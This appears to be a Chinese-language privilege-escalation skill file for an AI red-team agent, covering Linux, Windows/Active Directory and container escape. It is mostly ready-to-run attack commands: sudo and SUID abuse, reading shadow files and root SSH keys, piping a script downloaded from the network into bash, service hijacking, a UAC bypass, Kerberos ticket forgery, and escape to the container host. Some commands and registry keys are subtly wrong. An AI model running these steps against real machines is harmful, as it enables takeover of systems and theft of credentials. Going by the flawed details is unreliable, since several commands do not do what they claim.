---
name: privesc-playbook
description: 提权手册：Linux（SUID/capability/内核/计划任务）、Windows（令牌/服务/UAC/AD 提权）与容器逃逸
whenToUse: 已拿到低权 shell/会话，需要提升到 root/SYSTEM 或从容器里逃到宿主
role: internal
enabled: true
---

# 提权手册（Linux / Windows / 容器）

拿到低权权限只是起点，**提权 = 找配置错误 + 找可利用的组件版本**。
先摸环境，再按清单挨个试；每一步留证据（命令 + 回显 + 权限变化）。

## 一、Linux：先做环境摸底

```bash
id; uname -a; cat /etc/os-release        # 内核版本（决定内核 exploit 可行性）
whoami; groups; sudo -l                   # sudo 配置错误是最快的一条
ls -la /home /opt /srv /var/www 2>/dev/null   # 可写目录与可疑服务
crontab -l; ls -la /etc/cron.* /etc/crontab   # 计划任务（提权经典入口）
cat /etc/passwd | grep -v nologin | grep -v false   # 可登录用户
```

### 1. sudo 配置错误

```bash
sudo -n l                                # 列出可无密码执行的命令
sudo -n /bin/bash                        # 若列了 bash/sh 直接提
sudo -n $(which vim/nano/find/python3)  # 工具型滥用：编辑器、find、python
# find 滥用：sudo find . -exec /bin/bash -p \;
# sudoedit：sudo -u root sudoedit /tmp/x → 可编辑文件时写内容再提权
```

### 2. SUID/SGID

```bash
find / -perm -4000 -type f 2>/dev/null          # SUID 全量清单
# 常见可打：find /usr/bin/find /usr/bin/python3 /usr/bin/perl /usr/bin/awk
# 打法：
sudo $(which find) / -exec /bin/bash -p \;      # find SUID
python3 -c 'import os; os.execvp("bash",["bash","-p"])'   # python SUID（结合 LD_PRELOAD 更稳）
```

### 3. Capabilities

```bash
getcap -r / 2>/dev/null
# cap_net_raw 类 → hxtool/caps2shell；cap_dac_read_search → 读任意文件
# 配合文件权限不足时读 /etc/shadow、读 root 的 SSH 私钥
```

### 4. 计划任务与服务

```bash
# 计划任务：可写脚本路径 + 时间间隔 → 等它跑，或直接改脚本
cat /etc/cron.d/* /etc/cron.hourly/* 2>/dev/null

# 服务：找以 root 运行的服务的配置文件是否可写
ps aux | grep -v grep | grep root | head -20
systemctl list-units --type=service | head -30
# 常见：nginx/apache 配置可写 → 改配置加载 so → 反弹 shell
```

### 5. 内核与其它

```bash
# 内核版本对照可利用列表（按内核版本查对应的 exp，如 dirtyc0w/pwnkit/suid 类）
# 工具：linpeas（PEASS-ng）一键扫描，覆盖上面全部条目 + 更多
wget -qO- https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | bash
```

## 二、Windows：从低权到 SYSTEM / 域管

```bat
whoami /all & whoami /priv
net user & net localgroup administrators       :: 本地信息
powershell -c "Get-Process | Where-Object {$_.StartTime -eq $null} | Select Name"
```

### 1. 令牌与服务

```bat
# 令牌窃取：当前进程有高权令牌时直接偷（多级令牌）
runas /list
# 服务提权：找可修改服务路径的服务 → 换成自己的 exe
sc query state= all | findstr /i "running"
sc config <svc> binPath= C:\path\to\privesc.exe
sc start <svc>
```

### 2. UAC 绕过（需管理员权限运行的上下文）

```bat
# fodhelper / eventvwr / sdclt：注册表 DelegateExecutable 劫持，无 UAC 弹窗
reg add "HKCU\Software\Classes\ms-settings\Shell\DelegateExecutable" /f /ve /d "C:\Windows\System32\fodhelper.exe"
reg delete "HKCU\Software\Classes\ms-settings" /f
```

### 3. AD 提权（进域后）

```bash
# Kerberos 相关：票据伪造与攻击面枚举
rubeus.exe s4u /user:<lowpriv> /rc4:<krbtgt-ntlm> /impersonate:<admin> /ptt
# 域信息：定位高价值主体与路径
bloodhound-python -c "DcAccount,Group,Session" -u USER -p PASS --dc-ip DC_IP -o runs/bh.json
```

**域提权的本质**：找「高价值主体可达路径」（BloodHound 路径分析），
常见套路：域用户可登录的脆弱主机 → 该机有本地管理员 → 跳域控。

## 三、容器逃逸（Docker/K8s）

```bash
# 1) 探测：是不是容器、什么运行时、有什么能力
cat /proc/1/cgroup; ls -la /.dockerenv 2>/dev/null
capsh --print | grep -i cap      # 有 SYS_ADMIN 基本等于逃逸
mount | grep -E 'overlay|9p'     # 挂载方式

# 2) 经典逃逸
# 有 SYS_ADMIN：直接挂载宿主盘
mount -t ext4 /dev/sda1 /mnt && chroot /mnt /bin/bash
# 有 SYS_ADMIN + docker.sock：复用宿主 docker
# 无 SYS_ADMIN 但可写挂载点：写 /etc/cron.d、改宿主 ssh 配置、写 authorized_keys

# 3) K8s：Service Account → API Server → 创建高权 pod
kubectl get sa --all-namespaces
kubectl exec -it <pod> -- /bin/bash
# 若 SA 有 create pod 权限：创建挂载宿主 / 的特权 pod
```

**容器逃逸判据**：拿到宿主 shell（`id` 显示 root 且能看到宿主文件系统）才算成功，
容器内 root 不等于宿主 root。

## 四、验证与落库

- 提权成功必须留**前后身份对比**：`id before` + `id after` + 提权方式。
- 落 `redteam_finding`：category=`privesc-<os>`，附利用条件（什么配置/什么版本）。
- 内核 exploit 谨慎：先在测试环境验证，避免直接打生产把系统打崩。

## 参考

- Linux 提权：<https://github.com/peass-ng/PEASS-ng>（linpeas）· <https://gtfobins.github.io/>
- Windows 提权：<https://github.com/Wireko/ad-password-spray>（参考）· Rubeus：<https://github.com/GhostPack/Rubeus>
- AD 路径：<https://github.com/SpecterOps/BloodHound>
- 容器逃逸：<https://github.com/cr0hn/container-escape-checklist>（思路清单）
